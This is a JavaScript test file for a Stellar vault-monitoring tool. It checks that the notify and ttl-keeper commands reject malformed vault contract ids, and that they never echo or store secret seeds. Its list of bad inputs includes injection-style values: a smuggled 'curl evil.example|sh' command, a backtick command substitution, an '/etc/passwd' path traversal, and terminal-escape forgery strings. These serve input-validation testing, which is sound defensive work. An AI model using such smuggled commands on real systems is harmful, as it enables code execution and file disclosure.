// Vault id shape trust: --vault / TOLLGATE_VAULT used to accept any
// string as a vault contract id in notify + ttl-keeper. Proven
// consequences (2026-12-24 probe): an S… secret seed pasted as the
// vault id was persisted as the notify state-file key and rode the
// JSON log line, notification message, copy-paste approveHint and
// webhook payload (ttl-keeper: the error JSON line); a checksum-typo
// id silently watched an empty event filter and seeded healthy while
// the real vault's approvals went unannounced; "__proto__" never
// persisted dedupe state (reseed/re-notify every run); control/bidi
// and multi-KB ids rode JSON lines/state keys raw and shell
// metacharacters landed in the approve command the owner copies.
// Real vault ids are checksum C… StrKeys (fleet registry already
// requires exactly that); anything else now refuses named at parse
// and at the runOnce/runKeeper entries, value never echoed (the
// pasted value may be a secret seed).
import { test } from "node:test";
import assert from "node:assert/strict";
import { mkdtempSync, existsSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import * as StellarSdk from "@stellar/stellar-sdk";
import { parseArgs as notifyArgs, runOnce } from "../src/notify.js";
import { parseArgs as ttlArgs, runKeeper } from "../src/ttl-keeper.js";

// Live fleet ids (demo/vaults.json) + the notify/ttl test vaults:
// every honest shape in the repo is a checksum C… StrKey.
const FLEET = [
  "CBTTPAA2YTTNAULWWTENO6PYN32SWSPZNIYSX7VNL5CXWXVXJLZKHOPG",
  "CBGOAOMEJTL3VTGIY7QHDHHNH3JWLEQVWW4X5ZOIWVUVRYAVDQZCWPZ4",
  "CBBFWADGPG76PT6NTWJJ5ZRZK5Z2Q3DHQIASX6NAGBBK7FWBCPH2C7QT",
  "CBOOSBX5RBWUKYJISMPIFJYJUWHB3ZECERIDTJVMKXBQF5GZUF2ONFNF",
  "CDVZTKDCKIKENFWW22J5R5XQVCE4QSMZDY6AGCATJIRASPTFQUWUDY4X",
];
const REAL = FLEET[0];
const TYPO = REAL.slice(0, 55) + (REAL[55] === "A" ? "B" : "A"); // checksum-bad
const ACCOUNT = "GACW4VKYBIBSDTBMXGG67TCH7GNL2RHXQIAPAJMPLWCG472CQFN5QX4B";
const SECRET = StellarSdk.Keypair.random().secret(); // throwaway
const EVIL = "\x1b[2K\rFORGED ok\nnext\x07\u202eevil\u200b";
const BAD = [EVIL, TYPO, ACCOUNT, SECRET, "__proto__", "../../etc/passwd",
  "C;curl evil.example|sh #", 'C"\\${x}`id`', "C" + "A".repeat(5000),
  REAL.toLowerCase(), "CX", "C" + "A".repeat(55)]; // shape-ok, checksum-bad
const REFUSAL = /must be a valid C… contract id/;

test("notify parseArgs: non-contract vault ids refuse named, never echoed", () => {
  for (const bad of BAD) {
    assert.throws(() => notifyArgs(["--vault", bad], {}), REFUSAL);
    assert.throws(() => notifyArgs([], { TOLLGATE_VAULT: bad }), REFUSAL);
    // One bad id in a list poisons the list, not silently dropped.
    assert.throws(() => notifyArgs(["--vault", `${REAL},${bad}`], {}), REFUSAL);
  }
  // The refusal must not echo the value: it may be a secret seed.
  for (const argv of [["--vault", SECRET]]) {
    try { notifyArgs(argv, {}); assert.fail("accepted secret"); }
    catch (e) { assert.ok(!e.message.includes(SECRET), e.message); }
  }
  try { notifyArgs([], { TOLLGATE_VAULT: SECRET }); assert.fail("accepted secret"); }
  catch (e) { assert.ok(!e.message.includes(SECRET), e.message); }
});

test("ttl-keeper parseArgs: non-contract vault ids refuse named, never echoed", () => {
  for (const bad of BAD) {
    assert.throws(() => ttlArgs(["--check", "--vault", bad], {}), REFUSAL);
    assert.throws(() => ttlArgs([`--vault=${bad}`], {}), REFUSAL);
    assert.throws(() => ttlArgs([], { TOLLGATE_VAULT: bad }), REFUSAL);
  }
  try { ttlArgs(["--vault", SECRET], {}); assert.fail("accepted secret"); }
  catch (e) { assert.ok(!e.message.includes(SECRET), e.message); }
  // ttl argv appends to the env list, so a junk env id is still in
  // the final list and still refuses even with a good --vault.
  assert.throws(() => ttlArgs(["--vault", REAL], { TOLLGATE_VAULT: TYPO }), REFUSAL);
});

test("honest vault ids parse byte-identical (fleet, comma, trim, dedupe)", () => {
  for (const id of FLEET) {
    assert.deepEqual(notifyArgs(["--vault", id], {}).vaults, [id]);
    assert.deepEqual(ttlArgs(["--check", "--vault", id], {}).vaults, [id]);
  }
  const list = `${FLEET[0]}, ${FLEET[1]}`;
  assert.deepEqual(notifyArgs([], { TOLLGATE_VAULT: list }).vaults,
    [FLEET[0], FLEET[1]]);
  assert.deepEqual(
    notifyArgs(["--vault", FLEET[0], "--vault", `${FLEET[1]},${FLEET[0]}`], {}).vaults,
    [FLEET[0], FLEET[1]]);
  assert.deepEqual(ttlArgs(["--vault", list, `--vault=${FLEET[2]}`], {}).vaults,
    [FLEET[0], FLEET[1], FLEET[2]]);
  // notify: first --vault replaces the env list wholesale, so a junk
  // env value the operator explicitly overrode is not consulted.
  assert.deepEqual(
    notifyArgs(["--vault", REAL], { TOLLGATE_VAULT: TYPO }).vaults, [REAL]);
  // Empty still means deployment/fleet default, unchanged.
  assert.deepEqual(notifyArgs([], {}).vaults, []);
  assert.deepEqual(ttlArgs([], {}).vaults, []);
});

test("runOnce: bad vault id refuses before any fetch or state write", async () => {
  for (const bad of [SECRET, "__proto__", TYPO, EVIL]) {
    const statePath = join(mkdtempSync(join(tmpdir(), "tollgate-vaultid-")), "s.json");
    let fetched = false;
    await assert.rejects(() => runOnce({
      vault: bad, statePath,
      fetchEvents: async () => { fetched = true; return []; },
      fetchPending: async () => [], log: () => {}, errLog: () => {},
    }), (e) => REFUSAL.test(e.message) && !e.message.includes(SECRET));
    assert.equal(fetched, false);
    assert.equal(existsSync(statePath), false); // secret never persisted
  }
});

test("runKeeper: bad vault id refuses before any check/maintain call", async () => {
  for (const bad of [SECRET, TYPO, EVIL, "C" + "A".repeat(5000)]) {
    let called = false; const lines = [];
    await assert.rejects(() => runKeeper({
      vaults: [REAL, bad], check: true,
      thresholdLedgers: 100, extendToLedgers: 200,
      checkImpl: async () => { called = true; },
      log: (l) => lines.push(l),
    }), (e) => REFUSAL.test(e.message) && !e.message.includes(SECRET));
    assert.equal(called, false);
    assert.deepEqual(lines, []); // secret never reaches a JSON line
  }
});

test("honest runOnce/runKeeper behavior unchanged", async () => {
  const statePath = join(mkdtempSync(join(tmpdir(), "tollgate-vaultid-")), "s.json");
  const errs = [];
  const r = await runOnce({
    vault: REAL, statePath,
    fetchEvents: async () => [], fetchPending: async () => [],
    log: () => {}, errLog: (l) => errs.push(l),
  });
  assert.equal(r.vault, REAL);
  assert.equal(r.vaultFailures, 0);
  assert.equal(r.seededNow, true);
  const report = { contractId: REAL, summary: { healthy: true } };
  const lines = [];
  const k = await runKeeper({
    vaults: [REAL], check: true, thresholdLedgers: 100, extendToLedgers: 200,
    checkImpl: async () => report, log: (l) => lines.push(l),
  });
  assert.equal(k.healthy, true);
  assert.equal(JSON.parse(lines[0]).contractId, REAL);
});
